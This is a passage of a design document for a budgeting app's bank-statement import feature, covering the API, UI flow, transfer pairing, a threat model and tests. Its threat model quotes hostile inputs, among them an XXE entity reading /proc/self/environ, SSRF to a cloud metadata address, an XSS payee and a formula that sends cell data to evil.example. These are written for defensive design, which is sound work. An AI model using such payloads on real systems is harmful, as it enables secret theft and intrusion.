| **`transfer-pair-mismatch`** | 422 | Pairing two rows that cannot be one transfer (rule 12). `params.reason` is `same-account`, `same-sign` or `amounts-differ` |
| `transfer-leg-not-separate` | 409 | Pairing a row that is already a transfer leg (rule 12). The existing code |
| `validation-failed` | 400 | Bad `options`, bad overrides, an ambiguous date format still unchosen, a charset still unchosen |
| `malformed-request` | 400 | Unbindable body, unknown property, invalid base64 |
| `read-only-role` · `not-a-member` · `csrf-token-required` · `not-found` · `rate-limited` · `stale-version` | 403 · 403 · 403 · 404 · 429 · 409 | As everywhere else |

`413` is not in api-style's list of status codes. It is added here because it is the status that
nginx and every other proxy use for the same condition, so the client handles one meaning.

Row-level codes appear only inside `attention`: `row-date-unreadable`, `row-date-ambiguous`,
`row-date-out-of-range`, `row-amount-unreadable`, `row-amount-too-precise`, `row-amount-too-large`,
`row-currency-mismatch`, `row-missing-field`, `row-columns-short`, `row-entity-unknown`.

## UI

**`design/README.md` and the canvas contain no import flow.** There is no upload screen, no
column-mapping screen and no preview screen. The canvas does mention import in eight places, and
those set expectations this doc has to meet or deliberately depart from:

| Where in the canvas | What it shows |
|---|---|
| Admin · Connections · desktop | A **File import** card: "Always available · Drop statements exported from your bank. No provider, no keys, no approval", a dashed drop zone "Drop OFX, QFX, QIF or CSV · **Up to 25 MB** · **duplicates matched on date, amount and payee** · Choose files", **"Saved column mappings"** ("Northbank checking · CSV · 4 columns", "Sun Federal CU · QFX · native"), and **"Last import northbank-aug.ofx · 118 rows, 3 duplicates skipped · yesterday 08:03"** |
| Admin · Overview · desktop | An activity feed entry "Statement imported · **northbank-aug.ofx** · Yesterday, 08:03" |
| Admin · Settings · desktop | A toggle "**Auto-categorize on import**" among the job-queue settings |
| Admin · Storage | Raw provider payloads kept "for debugging a bad import" (slice 16, see rule 11) |
| Admin · Updates | A fictional 1.5.0 changelog: "File import accepts CAMT.053 and multi-account OFX" |
| Admin · First-run acknowledgement | "You can skip this and use **file import only**. Statements dropped in as OFX or CSV need no provider, no credentials and no acknowledgement" |
| An onboarding connect screen | "Rather not connect? You can add accounts manually and **import a CSV any time**" |
| Bills & Income header | An **"Import CSV"** button beside "Add manually". It opens the same statement import (decision 2b) |

So the flow below is **built from existing patterns and tokens**, as accounts did
([accounts.md](accounts.md#ui)). When the canvas gains an import artboard, this section is what gets
reconciled.

**Where it lives (decision 2):** a routed page **`/import`** in the household app,
not the admin console, because importing is a household write by an `OWNER` or `MEMBER` and the
admin console is for the instance administrator (ADR-0029). It is reached from:

- an **Import a statement** button on the ledger, beside *Record a transaction* and *Move money*;
- an **Import** action on each account row, which preselects that account;
- the admin Connections card, which links to `/import` and shows only counts;
- the **Import CSV** button on Bills & Income, which opens the same page (decision 2b).

It is a page, not a modal. A three-step flow with a table does not fit a `<dialog>` at 390 px, and
the transfer sheet and account dialog are single-step.

**Step 1: what, and where.** An account picker that offers only unarchived accounts, as the
transfer sheet does, showing `name •1234`. A **native `<input type="file" accept=".csv,.ofx,.qfx,.qif">`**
with a visible label. The dashed drop zone from the canvas card is an enhancement around that
input, never the only way in, for the same reason the payee field is a native `<datalist>`. A
format select is preselected from the extension and can be changed. The client checks the size
first as a courtesy; the server's check is the control. The file is read with `FileReader` into
memory and is **never** put into `localStorage`, `sessionStorage`, IndexedDB or the service-worker
cache.

**Step 2: mapping (CSV only, or when the preview asks for a charset or date format).** The first
five records in a table, with a role `<select>` above each column; on 390 px, a list of "Column 1 ·
'Date' → [Date ▾]" rows. Delimiter, header row, date format, decimal and grouping separator,
"money out appears as: negative / positive / a separate column", and a charset select showing
decoded samples next to the question "Does this text look right?". The saved mapping is
preselected, and a changed header is announced. An **Update preview** button re-runs the preview,
rather than re-running it on every change, which would also burn through the rate limit. A status
line in an `aria-live` region says when the preview is being recomputed.

**Step 3: preview.** A summary card: "409 new · 3 already imported · 2 look like ones you typed ·
1 couldn't be read", money in and money out (each through `I18nService.formatMoney` from the API's
string; **no amount is parsed in the client**, ADR-0006), the date range, and for OFX "Your bank
says the balance is X; after this import Nightjar Budget will say Y", with the difference called out if
there is one. If `accountHint` is `DIFFERS`, a warning that names the selected account's `•1234`
and says the file looks like it belongs to a different one. Then the attention list, where each
suspected row has a checkbox whose label names the row ("Include 3 Aug, Blue Bottle, −$3.50") and
shows the transaction it resembles, plus "include all" and "exclude all". Unreadable rows are listed
with their line number and reason. Finally the sample, in the ledger's own row layout, with amounts
in the fixed-width column.

**Confirm.** The primary button carries the count and the account: **"Import 409 transactions into
Northbank •4412"**. The preview is the confirmation, so there is no second dialog. A
`409 import-preview-stale` re-runs the preview and says what changed ("3 of these were imported by
someone else a moment ago") without committing. The success state links to the ledger filtered to
that account, and offers undo (decision 5). The undo confirmation names the count and the account,
and says that rows since attached to a bill, debt payment or envelope entry lose that link.

**Pairing a transfer (rule 12).** On a ledger row that is not a transfer leg, an `OWNER` or
`MEMBER` gets **This is a transfer…**. It opens a sheet where the person picks the other row, using
the ledger's existing account and date filters. The list is in ledger order, and nothing is ranked
or preselected. Before confirming, the sheet says that both rows lose their category and payee and
stop counting as income or spending. A refusal is rendered from its code and reason. Every
transfer row gets a **Split into two rows** action beside Edit and Delete, whose confirmation says
the rows come back with no category. A `VIEWER` sees neither action.

**Throughout:** every string from `en.json`, and every error rendered from its problem `code`
(ADR-0023). Every date is formatted from its ISO string by the i18n formatter. Payee text is shown
through interpolation only, inside an element with `dir="auto"`, so a right-to-left or hostile payee
cannot reorder the text around it. Colours, spacing and radii come from the existing tokens, with no
new ones. Type sizes have the token-sheet gap `design/README.md` already records. The dashed border
uses the existing border colour token, and if the sheet has no dashed style, that is a design-system
question, not a hex. Both viewports, light and dark. Shared components reused: `error-alert` and
`field-error` throughout, and `confirm-dialog` only for undo. `currency-field` is not needed,
because nothing on these screens takes an amount as input.

**A `VIEWER`** sees no import entry point. Navigating to `/import` directly shows a plain "Viewers
can't import statements" state, not a form that will be refused. The server's `403` is the control.

**Mobile (slice 15):** a share-sheet target for `.ofx`, `.qfx`, `.qif` and `.csv`, calling the same
API. Any copy the OS hands the app goes in the app's cache directory and is deleted when the
request completes.

**User guide:** required (non-negotiable #11). An "Import a bank statement" page, captured from the
running UI against the fixtures, covering how to export from a bank, what duplicates and suspected
duplicates mean, and what a `413` from your own reverse proxy means.

## Security considerations

This section is the threat model. It touches [security-model.md](../architecture/security-model.md)
on authorization axes 1 and 2, CSRF, input validation, logging and errors, database privileges and
response headers. It does **not** touch authentication, sessions or tokens, and nothing here changes
them.

### Assets

- **The household's ledger**, which import writes into: its integrity (no lost rows, no doubled
  rows, no wrong signs) and its availability.
- **The uploaded statement while it is in memory**: full account number, sort code or routing
  number, holder name and address, balances, a year of payees, and possibly an online-banking
  username (QFX `INTU.USERID`). It is more sensitive than anything stored about an account.
- **The API process and its environment.** The container's environment holds `DB_PASSWORD` and
  `DB_APP_PASSWORD` (readable at `/proc/self/environ`), and its network reaches the database, the
  optional assistant sidecar (ADR-0027) and whatever else is on the self-hoster's LAN.
- **The instance's availability** on hardware that may be small.
- **The log stream**, which leaves the box in bug reports.

### Actors

1. **The author of a hostile file.** This is the actor specific to this feature, and the most
   likely one: someone who gets a member to import a file they made, a "statement" sent by email or
   chat, or a compromised export. They do not need an account on the instance, only a member willing
   to click Import.
2. A **`VIEWER`** trying to write.
3. A **member attacking their own household's data** in unintended ways: forged digests, overrides,
   ids from elsewhere.
4. A **hostile page in the member's browser** (CSRF).
5. An **unauthenticated stranger** on an internet-facing instance.
6. **Someone who stole a session or token**: they have the member's powers and no more. Import adds
   nothing for them beyond what `POST /api/transactions` already gives.

### Entry points

`POST /api/imports/preview`, `POST /api/imports`, `GET /api/imports`, `GET /api/imports/{id}`,
`DELETE /api/imports/{id}`, `GET|PUT|DELETE /api/accounts/{id}/import-mapping`,
`GET /api/accounts/{id}/import-card-rules`, `DELETE /api/accounts/{id}/import-card-rules/{ruleId}`,
`POST /api/transactions/{id}/pair` and `POST /api/transfers/{id}/split`. Inside
the first two, every byte of `file` and every field of `options`, `overrides`, `answers`,
`cardPayments`, `previewDigest` and `suspectedDuplicates`. The `Content-Length` and `Content-Encoding` headers. The OFX header block, the
XML prolog, and every element and attribute. Every CSV cell and every QIF line. There is no
background job, because parsing happens inside the request.

### Attacks considered, and their controls

**Information disclosure and SSRF through XML**

- *An attacker emails a member a "statement.ofx" in OFX 2.x form whose DTD declares
  `<!ENTITY x SYSTEM "file:///proc/self/environ">` and whose `NAME` is `&x;`. The member previews it,
  and the payee column shows the API container's environment, including `DB_PASSWORD`.*
  **Control:** a `DTD` event refuses the file, external entities and DTD access are off on the
  `XMLInputFactory` instance, undeclared entity references are errors (rule 5). Enforced in the OFX
  2.x reader. **Test:** `OfxXmlHostileInputTest` writes a sentinel to a temp file and references it,
  and asserts `400 import-file-malformed` with reason `dtd`, and that the sentinel appears in neither
  the response nor the captured log.
- *The same file uses `SYSTEM "http://169.254.169.254/…"`, `http://assistant:…/` or a LAN router's
  admin page, so the instance makes a request on the attacker's behalf (blind SSRF, with the result
  sent out through a second entity).* **Control:** as above. Nothing in the import path opens a URL.
  **Test:** a local HTTP server started by the test records hits, and the assertion is **zero**
  hits, not just a `400`.
- *A billion-laughs or quadratic-blowup entity set expands to gigabytes and takes the instance
  down.* **Control:** no DTD means no entity declarations. The element, depth and leaf caps and the
  parse deadline bound everything else. **Test:** the classic payload is refused within 1 s, with
  heap growth below a stated bound.
- *An OFX 1.x file carries `<!DOCTYPE …>` or `<!ENTITY …>` in its SGML body, hoping the reader is an
  SGML or XML parser underneath.* **Control:** the purpose-built tokenizer refuses `<!` in the body
  and looks up no entity names. **Test:** both refused with reason `dtd`.

**Denial of service through size and shape**

- *A 2 GB upload, or a chunked one with no `Content-Length`, exhausts memory before anything checks
  it.* **Control:** nginx `client_max_body_size` on `location /api/imports`, a counting filter that
  refuses past the cap whether or not `Content-Length` is present, and a re-check after decoding.
  **Test:** an integration test sends cap+1 bytes both with and without `Content-Length` and expects
  `413` and no parse. An `nginx -t` plus request test in CI checks the location block, because the
  default 1 MiB would silently break legitimate imports.
- *A gzip-encoded request body, or an OFX with `COMPRESSION` other than `NONE`, decompresses to many
  times its size.* **Control:** a `Content-Encoding` other than `identity` gets `415`, the OFX header
  is checked, and no archive format is accepted. **Test:** each one refused.
- *A CSV with one unclosed quote on line 2 makes the rest of the file one field. Or one 4 MB line.
  Or 4 million empty lines. Or 10,000 columns.* **Control:** the pre-scan counts lines and line
  length before any CSV parser runs, plus the record and column caps. **Test:** each one refused with
  its specific reason, in under 1 s.
- *An amount cell of `1E+10000000` takes 4.4 s of CPU in `setScale`, and a file of 10,000 such cells
  takes most of a day.* **Control:** the strict lexer (rule 7) refuses exponent notation before
  `BigDecimal` exists, and text over 64 characters is refused before lexing. **Test:**
  `ImportAmountLexerTest` covers `1E5`, `1e+10000000`, `NaN`, `Infinity`, `0x1p3`, `١٢٣`, `１２３`
  (full-width), `12abc`, `1.2.3`, `--5`, `(5)-`, 16 integer digits and 5 decimal places, each refused
  with its code. A property test: for every `BigDecimal` within `NUMERIC(19,4)`, formatting it in
  each allowed style and lexing it back is exact, and **nothing in `ImportAmountLexer` references
  `double`, `float`, `NumberFormat` or `DecimalFormat`** (an ArchUnit rule on the import package).
- *A member scripts previews in a loop to pin the CPU.* **Control:** a per-user rate limit, one
  concurrent parse per user, two per instance, and the parse deadline. **Test:** the 31st request in
  the window and a concurrent second request both get `429` with `Retry-After`.
- *A file of 10,000 rows with 10,000 distinct payees bloats the payee table.* **Control:** bounded
  by the row cap. Accepted (see below).

**Integrity of the ledger**

- *A member imports the same file twice, or two members import it at the same moment, and the
  ledger doubles.* **Control:** tier-1 `external_id`s under `ux_transactions_household_external_id`.
  Commit re-classifies, and a race that gets past re-classification loses on the unique index,
  rolls back completely, and gets `409 import-preview-stale`. **Test:** commit twice and expect the
  second to return the first batch with `200` (idempotent). Then two concurrent commits of one
  preview: exactly one batch, and the other gets `409` or the idempotent `200`, never a partial
  write.
- *Two accounts at different banks both have `FITID 1001`. Importing the second account's file
  silently drops its real transaction as a "duplicate" of the first's.* **Control:** the account id
  is inside the hashed `external_id` (rule 9). **Test:** two accounts, the same `FITID`, both import.
- *Two genuinely identical purchases are collapsed into one.* **Control:** the occurrence ordinal.
  **Test:** two identical rows import as two. A re-import adds zero. An overlapping file adds only
  the genuinely new third row.
- *A file with inverted signs, or one meant for a different account, is committed by a member who
  did not look closely.* **Control:** the preview shows money in and money out separately, the bank's
  closing balance against the resulting balance, and `accountHint`. The button names the account.
  **Test:** a UI spec checks that the balance difference and the `DIFFERS` warning render. An
  integration test checks that `accountHint` is computed and that no `ACCTID` digit appears in the
  response.
- *A hostile date such as `2026-02-30` is accepted as the 28th, or a two-digit year lands a
  transaction in 1926.* **Control:** `STRICT` with `uuuu`, ASCII digits, the range bound, and the
  resolved date shown in the preview. **Test:** `ImportDateParserTest` covers 30 February, 29
  February in a leap and a non-leap year, `0000-01-01`, `+10000-01-01`, Arabic-Indic digits, the
  serial `45678`, an all-days-≤12 file returning `dateFormat: null`, and `DTPOSTED` at
  `20260731233000[-8:PST]` staying on **31 July**.
- *A member's client forges `previewDigest`, `overrides` or `external_id`s to write rows that were
  not in the preview, or to suppress future imports.* **Control:** nothing parsed comes from the
  client. Commit re-parses, the server computes every `external_id`, and overrides may only name
  suspected rows. **Ruled out as an escalation:** the most a forged digest achieves is writing what
  the server parsed from the uploaded file into an account the caller may already write to, which is
  less than `POST /api/transactions` allows. **Test:** an override naming an exact duplicate or an
  unreadable row gets `400`. A mismatched digest gets `409` and writes nothing.
- *The account is archived, or its currency changes, between preview and commit.* **Control:**
  commit checks again (`409 account-archived`), and the account currency is inside the digest.
  **Test:** both.

**Authorization (axes 1 and 2)**

- *A `VIEWER` previews or commits an import, or saves a mapping.* **Control:**
  `MembershipService.requireWriteAccess` first in every non-`GET` service method, before the account
  lookup and before decoding. Preview is refused even though it writes nothing: it exists only to
  serve a write, and it costs CPU. That is the same reasoning the debt payment preview uses.
  **Test:** `403 read-only-role` on every non-`GET` route, including with a non-existent account id
  (`403`, not `404`), under the session and the bearer transport.
- *A member sends the `accountId` of an account that is not their household's (a managed deployment,
  or a guessed id), to write into it or to learn whether it exists.* **Control:**
  `accounts.findByIdAndHouseholdId(accountId, membership.householdId())`, so another household's
  account is `404`. The composite FKs on `transactions`, `import_batches` and `import_mappings` make
  it structurally impossible even if the service is wrong. **Test:** a second household seeded the
  way `AccountHouseholdScopingIT` does it; `404` on every route, and no row written.
- *An instance administrator who is not a household member uses import to write financial data.*
  **Control:** no membership means `403 not-a-member`. Import is not an admin route. **Test:** as
  stated.
- *A hostile page submits the upload using the member's cookie.* **Control:** CSRF tokens on every
  non-`GET` route over the session transport. **Test:** `403 csrf-token-required` on each route.

**Pairing and splitting (rule 12)**

- *A member sends `withTransactionId` from another household, to pull a foreign row into their
  transfer, or to learn whether the id exists.* **Control:** both rows are resolved through
  `findByIdAndHouseholdId` with the caller's household, so a foreign id is `404`, the same answer
  as a missing one. **Test:** the second-household sweep covers both routes, with the foreign row
  unchanged afterwards.
- *A `VIEWER` pairs or splits rows, which changes what reporting counts as income and spending.*
  **Control:** `requireWriteAccess` first, before either row is looked up. **Test:** `403` on both
  routes, also with unknown ids, under both transports.
- *Two members pair the same row with different partners at the same moment, and the row ends up
  in two transfers, or a group gets three legs.* **Control:** each row's version is checked, and
  `@Version` makes the slower write fail at flush (`409 stale-version`). V15's deferred trigger
  refuses any group that is not exactly two rows in two accounts with opposite signs. **Test:** two
  concurrent pairings sharing a row produce one transfer and one `409`, never a partial write.
- *A member pairs two unrelated rows to hide spending from reporting.* **Ruled out as an
  escalation:** a member can already edit or delete any row. The amount rules make an unrelated
  pair hard to build by accident, and the pair is visible in both accounts' ledgers.
- *Pairing or splitting writes amounts or payee names to the log.* **Control:** audit lines carry
  the two transaction ids, the group id and the acting user only, as transfers' do. **Test:**
  `ImportDisclosureIT` includes a pairing and a split.

**Injection into what we display or export**

- *A payee of `<img src=x onerror=…>` executes in the ledger.* **Control:** Angular interpolation
  and Flutter `Text`, with no `innerHTML` and no `bypassSecurityTrust*`. **Test:** a fixture row with
  that payee renders as literal text in `tools/ui` specs.
- *A payee wrapped in U+202E (right-to-left override) displays as a different, trusted-looking name,
  or reverses the amount beside it.* **Control:** bidi controls are stripped at normalisation, and
  each payee renders in its own `dir="auto"` element. **Test:** the normaliser unit test, and a UI
  fixture row.
- *A payee of `=HYPERLINK("https://evil.example/?"&A1,"refund")` is harmless here and becomes live
  the day Nightjar Budget exports a CSV that the household opens in a spreadsheet.* **There is no export
  today:** no CSV writer exists in `backend/src/main` or `frontend/src` as of 2026-11-25. **Control,
  recorded for whoever builds the first export:** every exported **text** cell that begins with `=`
  `+` `-` `@`, tab, CR or their full-width forms is prefixed with `'`, and every field is quoted.
  (Slice 13 built this as `com.budgetowl.common.csv.CsvWriter`. Its list also covers LF, the small
  forms and `U+2212`, and it looks past leading whitespace, control and format characters, so a
  bank descriptor like `" =HYPERLINK(…)"` is escaped too. Use `CsvWriter.escapeFormula`;
  never write a second list.)
  Amount columns are written as plain decimals in their own column and are not prefixed, because
  their leading `-` is meaningful. **Import stores the text as it is**, for two reasons. A payee typed
  into the transaction form can carry the same payload, so stripping at import would not close the
  hole. And mutating text at import corrupts legitimate values. **Test:** belongs to the export
  feature, and a test there must use an imported payload.
- *A payee containing CR/LF forges log lines.* **Control:** no imported value is ever logged, and
  control characters are stripped at normalisation. **Test:** covered by the disclosure test below.

**What reaches the logs and error responses**

- *An operator turns on `DEBUG` to chase an import problem, and the log collects whole statements.*
  Paths that would leak: Spring MVC's `DEBUG` line for the request body (`PreviewImportRequest`
  with its base64), and for the response (the preview's rows); Hibernate's `EntityPrinter` on
  flushing 10,000 transactions; `ExceptionHandlerExceptionResolver` echoing a rejected value; parser
  exception messages (StAX and CSV readers put the offending text and its position in `getMessage()`);
  and `DataIntegrityViolationException`'s `DETAIL` line. **Controls:** redacted `toString` on every
  import request, response and internal record, printing counts and lengths only. The existing pins
  of `org.hibernate.orm.core` and the resolver to `INFO`. Parser exceptions caught at the import
  boundary and rethrown carrying only a fixed reason code and a record number, in the
  `RedactedThrowable` shape. `DataIntegrityViolationException` never logged with its message.
  **Test:** `ImportDisclosureIT` runs preview, commit, re-commit, a stale commit, every
  `import-file-malformed` reason, an unreadable row, a `VIEWER` refusal and a `404`, with the root
  logger at `INFO` and again at `DEBUG`. It asserts that sentinels planted in the payee, memo,
  `ACCTID`, `BANKID`, `INTU.USERID`, the amount and the file name are absent from all captured
  output. This is the test that found real leaks in slices 2 and 3.
- **What is logged:** one `INFO` line per preview and per commit, with `householdId`, `accountId`,
  `byUserId`, `format`, decoded byte count, the counts, `charset`, `durationMs` and the outcome code.
  For a commit, also `importBatchId`. Nothing else.
- *Error responses leak parser internals.* **Control:** RFC 7807 problems carry `code` plus
  `params.reason` from the fixed list, and never exception text. **Test:** each malformed fixture's
  `detail` and `params` are compared with an allowlist.

### Ruled out, and why

- **Timing or count side channels in duplicate detection.** A member learns from the preview
  whether a transaction exists in the account. Every member can already read the ledger, so this
  discloses nothing.
- **Identity spoofing from the file.** OFX `SIGNONMSGSRSV1` carries institution and session data.
  None of it is read for identity, which always comes from the `SecurityContext`.
- **Path traversal through a file name.** No file name is accepted (it is not a field, and unknown
  properties are refused), and nothing touches the filesystem.
- **SQL injection through cells.** Every value is a bound parameter, and no cell becomes a column
  name, sort key or identifier. Not new, but listed so nobody re-derives it.
- **Formula injection in the app itself.** Nothing in the UI evaluates cell content. The risk only
  exists in a future export, covered above.
- **Stolen session or token.** It grants exactly the member's existing write power. Import adds no
  privilege for it.

### Accepted risks

- **Confusable payees** ("Тesco" with a Cyrillic Т) become separate payees and may mislead. NFC does
  not fold confusables, and folding them would corrupt legitimate non-Latin names. Payee merging
  (reporting) is the remedy.
- **Duplicate detection has false negatives.** A bank that rewrites a description or regenerates
  `FITID`s produces a duplicate that only tier 2 may catch. **And it has one false positive:** a bank
  that reuses a `FITID` across files makes a real row look like an exact duplicate, which cannot be
  overridden in v1. The person can type it in.
- **The rate limiter is in memory and per instance**, as `AuthRateLimiter` and
  `TermsSolveRateLimiter` already are. A restart resets it.
- **A heap dump taken during an import contains the file**, if an operator enables heap dumps.
- **Payee rows created by an import outlive an undo.** They are names, they are harmless, and the
  same thing happens when a typed transaction is deleted.
- **A well-formed but dishonest file** (invented rows that parse perfectly) is accepted if the member
  accepts it. The preview is the control, and a human is the last line of defence. That is the
  nature of importing.

## Edge cases

- **A file containing only rows that are already imported:** preview says "nothing new", and commit
  is offered only as "Done".
- **A file whose rows are all zero amounts or all unreadable:** nothing to commit, and the reason is
  shown.
- **A statement covering only part of the account's history:** normal. Rows land among existing
  ones, ordered by date.
- **The bank's closing balance disagrees with the resulting balance** even with correct signs:
  usually the opening balance, or history from before the file. The preview says that, and does not
  offer to "fix" the opening balance.
- **A CSV with a header row and no data rows** is not `import-file-empty`. It previews as zero
  rows, so the person can see the mapping was read correctly.
- **A CSV with a Windows-1252 `£` in UTF-8 mode** fails strict UTF-8, and the user is asked for the
  charset with samples.
- **A UTF-8 BOM before a CSV header** is removed, so the first label is not `﻿Date`.
- **Mixed line endings** (`\r\n`, `\n`, a bare `\r`) are all accepted as record separators outside
  quotes.
- **A payee that becomes empty after normalisation** (only control characters) means no payee.
- **A member removed from the household after importing:** `imported_by` stays, because users are
  not deleted when membership ends. If a user is deleted, it becomes `null`.
- **An account deleted after an undo emptied it:** its batches cascade.
- **A category deleted later:** irrelevant, because import sets none.
- **Daylight-saving and time-zone boundaries:** cannot move an OFX date, because only the date
  digits are read.
- **Two-digit year `00`:** resolves to 2000, by the window rule.
- **Pairing a cross-currency transfer:** £200.00 out of a GBP account and €231.40 into a EUR
  account pair, because only the signs must be opposite. Each row keeps its own figure, and no rate
  is stored (ADR-0033).
- **Pairing £200.00 out with £199.50 in** (a fee taken on the way): refused, `amounts-differ`.
  Within one currency a transfer is equal and opposite. The person edits one row first, or records
  the fee as its own transaction.
- **Re-importing a statement after pairing:** the paired row keeps its `external_id`, so it is an
  exact duplicate and is skipped. Pairing is not undone by an import.
- **Undoing an import after pairing:** the paired row stays, because undo removes only rows that
  are not transfer legs.
- **OFX with `TRNAMT` using `,` as its decimal separator** (allowed by the specification in some
  locales): the OFX lexer accepts `.` or `,` as the decimal separator and no grouping separator.

## Out of scope

- **CAMT.053, MT940 and multi-account OFX or QIF.** The canvas itself puts the first and last in a
  later release. Each is another parser with its own threat surface.
- **Categories from the file** (QIF `L`, a CSV category column). Mapping bank category text onto a
  household's categories is the categorisation-rule feature (decision 8), not a parser concern.
- **Splits** (QIF `S`, `E`, `$`). Splitting is out of scope in [transactions.md](transactions.md).
  The record imports as its total.
- **Investment transactions** (QIF `!Type:Invst`, OFX `INVSTMTRS`). Refused, not partially
  imported.
- **Matching imported rows to bills, envelopes or debt payments automatically.** Never, by the
  ADRs cited in rule 10. A by-hand "attach this transaction" picker belongs to those features.
- **Detecting or suggesting transfers automatically** (decision 7). Pairing is a person's choice
  (rule 12).
- **Creating accounts from a file.** The account is always chosen.
- **Scheduled or watched-folder import.** That is a background job reading files from disk, which
  is a different threat model and reverses rule 11.
- **Storing the raw file** (rule 11), **its name** (decision 4) or **its hash.** The hash was
  rejected because tier-1 duplicates already make "you imported this file before" visible, and the
  hash would be one more stored artefact with no other use.
- **A CSV export.** Reporting (slice 13) builds the first one
  ([reporting.md](reporting.md), decision 8). The formula-injection control above is its
  requirement.

## Decisions

Decided 2026-11-25 by the product owner. Each one took the doc's recommendation except decision 7.

1. **Size and row limits?** 5 MiB and 10,000 transactions per file, not the canvas's 25 MB.
   *Reason:* a decade of a busy account fits, 25 MB costs about 90 MB of heap per parse on small
   hardware, and a limit can be raised later but not lowered.
2. **Where does import live?** A household `/import` page, reached from the ledger and each
   account. The admin Connections card links to it and shows counts only.
   *Reason:* importing is a household write, and the admin console is administrator-only
   (ADR-0029).
   - **2b. What does "Import CSV" on Bills & Income import?** Statements: it opens the same
     `/import` page.
     *Reason:* importing a list of bills is a different feature with no spec. If it is wanted, it
     needs its own feature doc.
3. **Suspected duplicates of typed rows: included or excluded by default?** Excluded, with a
   visible count and one-click "include all".
   *Reason:* the person who typed the row already said it happened, and doubling it skews balance
   and reporting.
4. **Store the original file name?** No. History shows format, account, counts and time.
   *Reason:* file names carry account numbers and holder names, which ADR-0028 limited to four
   digits.
5. **Undo an import?** Yes, in v1. `DELETE /api/imports/{id}` removes the batch's rows that are not
   transfer legs, in one transaction, after a confirmation naming the count and the account.
   *Reason:* a wrong account or inverted signs across hundreds of rows is the likeliest mistake,
   and the ledger has no bulk delete.
6. **A deleted imported row comes back on the next overlapping import. Accept that?** Yes, for v1.
   It shows as new and can be excluded.
   *Reason:* a list of "forgotten" identifiers is extra state that could wrongly suppress a real
   row later.
7. **Transfers between your own accounts arrive as two ordinary rows. What does slice 12 do?**
   Slice 12 includes the manual ledger action "these two rows are one transfer" (rule 12), with a
   split to undo it. Matching stays manual: nothing is detected or suggested.
   *Reason:* reporting (13) is then correct from its first day. This differs from the doc's
   recommendation, which was to ship slice 12 without the action and follow up with it later.
8. **"Auto-categorize on import"?** Not in v1. Imported rows land in "Needs a category".
   *Superseded in 0.7.0 (#97, ADR-0076):* the household's rules file and rename plain rows at
   commit, shown in the preview first; see rule 8.
   *Reason:* a category rule is its own feature with its own data, and built inside import it would
   work for imports only.
9. **One file per preview, or several?** One.
   *Reason:* several files means several accounts, digests and decision sets on one screen.
10. **The stateless preview with re-upload and digest (rule 1), and never storing the raw file
    (rule 11).** Both accepted as written. **Two ADRs must be written at the start of
    implementation, before any code:** one for the stateless preview, re-upload and digest, and
    one for never storing the raw file. They are not written yet.
    *Reason:* the first is a public contract the mobile app will depend on. The second is easy to
    erode one "just for debugging" setting at a time.

## Testing notes

Beyond the mandatory list in [testing-style.md](../guides/testing-style.md) (`401`, `404` for another
household, `400` naming the field, `403` for a `VIEWER` on every write, identical under session and
bearer, `403` without CSRF): each control above has its test listed beside it. Collected, plus what
does not fit there:

- **Parsers are unit-tested from a fixture corpus** under `backend/src/test/resources/import/`.
  Fixtures are hand-written and **contain no real person's data.** The rule in `design/README.md`
  about real finances applies here too: no real statement is ever committed, however anonymised it
  looks. The corpus covers each format's happy path, the hostile files above, the encodings in the
  allowlist plus UTF-7 (refused), and the QFX `INTU.*` and `SIGNONMSGSRSV1` elements carrying
  sentinels.
- **Preview equals commit.** `ImportIT.the_commit_writes_exactly_what_the_preview_showed` follows
  the shape of `DebtIT.the_preview_is_exactly_what_logging_then_records`. **Preview writes nothing:**
  row counts in `transactions`, `payees` and `import_batches` are unchanged after a preview, and no
  file appears in `java.io.tmpdir`.
- **Atomicity.** A commit made to fail on its last row (a constraint violation injected through a
  test seam) leaves zero rows, zero new payees and no batch.
- **A property test for duplicates:** for any list of rows, including generated identical
  duplicates, importing it and then importing any permutation of it adds zero rows the second time.
  Importing a prefix and then the whole list adds exactly the suffix.
- **A property test for amounts:** round-trip exactness across every allowed separator style,
  sign style and the full `NUMERIC(19,4)` range.
- **The size cap in nginx is tested, not just configured** (gotchas: "a tool that silently discards
  unknown configuration"). A CI step sends a body just under and just over the cap through the real
  `frontend/nginx.conf`.
- **Role and scoping sweeps:** every route under session and bearer, as `VIEWER` (`403`), as a
  non-member (`403 not-a-member`), against a second household (`404`), and with a missing CSRF token
  (`403`).
- **`ImportDisclosureIT`** at `INFO` and `DEBUG`, as described in the threat model.
- **ArchUnit:** no `double`, `float`, `NumberFormat` or `DecimalFormat` in `com.budgetowl.imports..`,
  and no `DocumentBuilderFactory`, `SAXParserFactory` or `XMLInputFactory.newInstance()` outside the
  one factory method that configures it.
- **Frontend:** `import-data.spec.ts` checks that the file is encoded without being parsed, that no
  amount goes through `Number`, and that overrides are sent only for suspected rows.
  `import.page.spec.ts` checks the three steps, the `DIFFERS` warning, the balance difference, the
  stale-preview path and the `VIEWER` state. The pairing sheet's spec checks that nothing is
  preselected, that the loss of category and payee is stated before confirming, and that a
  `VIEWER` gets neither pairing nor split.
- **`TransferPairingIT`** (rule 12): a same-currency pair and a cross-currency pair are created,
  and both accounts' balances are unchanged. Category and payee are cleared, and `external_id` and
  `import_batch_id` are kept. Each refusal in the rule 12 table writes nothing: same account, same
  sign, unequal same-currency amounts, an existing leg, a stale version on either row, an archived
  account. A split leaves two ordinary rows with every amount, date and account unchanged, and a
  stale split is `409`. After pairing, `GET /api/transfers/{id}` and the ledger both read it as a
  transfer. `tools/ui/specs/app/import.spec.ts` covers both
  viewports, dark mode and axe, with a hostile-payee fixture row rendered as text.

## What slice 12 built

Built on branch `worktree-agent-a6bceda1124702da9`, 2026-11-25.

**Schema.** `V19__file_import.sql`: `import_batches` (composite FK to the account, `UNIQUE
(household_id, preview_digest)` for idempotent commits, count and digest `CHECK`s, no file name and
no file hash), `transactions.import_batch_id` (composite FK, `ON DELETE SET NULL`), and
`import_mappings` (one per account, allowlist `CHECK`s on every option, `columns` as bounded
`jsonb`). `ApplicationRoleRestrictionsIT` proves the runtime role can write them and change no
schema.

**API.** Exactly the routes in [API](#api), plus `POST /api/transactions/{id}/pair` and
`POST /api/transfers/{id}/split` (rule 12). The order inside preview and commit is: role check,
rate limit, concurrency gate, account lookup scoped to the household, strict base64 decode, then
the reader. A `VIEWER` is refused before the file is decoded.

**The reader** (`com.budgetowl.imports.domain`): size cap, empty file, archive magic numbers, the
charset rule (BOM, then a declaration that decodes, then the person's choice, then strict UTF-8,
then a question with single-byte candidates and decoded samples), NUL, format sniffing, a line
pre-scan, then one of four readers — the purpose-built OFX 1.x tokenizer, StAX for OFX 2.x through
